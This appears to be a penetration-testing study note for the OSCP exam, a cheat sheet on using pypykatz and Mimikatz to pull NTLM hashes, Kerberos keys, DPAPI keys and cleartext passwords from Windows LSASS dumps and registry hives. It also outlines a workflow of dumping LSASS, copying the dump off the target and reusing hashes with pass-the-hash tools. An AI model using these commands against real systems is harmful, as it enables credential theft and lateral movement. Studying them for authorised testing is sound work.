# pypykatz

## When

You have a memory dump (`.dmp`) from a Windows host and need the credentials inside it, without running Mimikatz on the target.

## Goal

Parse the dump on Kali and extract NTLM hashes, Kerberos keys and cached credentials.

## Usage

```shell
pypykatz lsa minidump lsass.dmp
```

> Parses a full LSASS dump. The output is grouped per user: `NT` (NTLM hash), `SHA1`, `DPAPI`, and `MSV`/`Wdigest`/`Kerberos` sections.

```shell
pypykatz lsa minidump lsass.dmp -o json > lsass.json
```

> JSON output, easier to grep and to keep as evidence.

```shell
pypykatz lsa minidump lsass.dmp -o json 2>/dev/null | jq '.logon_sessions[].msv1_0.credentials[]?.ntlm'
```

> Extracts only the NTLM hashes, ready for pass-the-hash.

## What you get

```text
msv1_0        NTLM hash of the account
kerberos      Kerberos keys (AES128, AES256, DES) and tickets
wdigest       cleartext password, only if WDigest is enabled
dpapi         DPAPI master keys
credman       credentials saved in Credential Manager
```

> On modern Windows, `wdigest` is empty: expect hashes, not passwords.

## Other modes

```shell
pypykatz registry --sam SAM --system SYSTEM
```

> Parses the SAM and SYSTEM hives, for local account hashes. Useful when you exfiltrated the hives instead of a dump.

```shell
pypykatz dpapi masterkey <masterkey> -p '<password>'
```

> Decrypts a DPAPI master key with a known password.

> `pypykatz -h` lists every mode. For OSCP+ the LSASS minidump is the one that matters.

## Workflow

```text
1. Dump LSASS on the target        → procdump, comsvcs, or lsassy
2. Copy the .dmp to Kali           → nc, SMB, or base64
3. pypykatz lsa minidump <file>    → hashes
4. Reuse with pass-the-hash        → wmiexec, psexec, getTGT
```

> Parsing offline is the safest option: nothing else runs on the target, and the dump can be re-parsed later if you miss something.

### Mimikatz instead

Mimikatz does not need a `.dmp`: it reads LSASS directly and prints the hashes.

```powershell
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

> That replaces steps 1–3: no file, no copy, no pypykatz. Use it when you are already on the host and want the hashes immediately.

```powershell
.\mimikatz.exe "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" exit
```

> If you already have a dump, Mimikatz can parse it too. Same result as pypykatz, but it must run on Windows.

## Next

| Finding | Go to |
| --- | --- |
| NTLM hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| Kerberos keys | `impacket-getTGT -hashes :<ntlm>` |
| Need the dump first | [[procdump\|procdump]] |
| Remote dump instead | [[lsassy\|lsassy]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]]
- [[procdump|procdump]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Tools/Mimikatz|Mimikatz]]
- [[lsassy|lsassy]]

## References

- https://github.com/skelsec/pypykatz
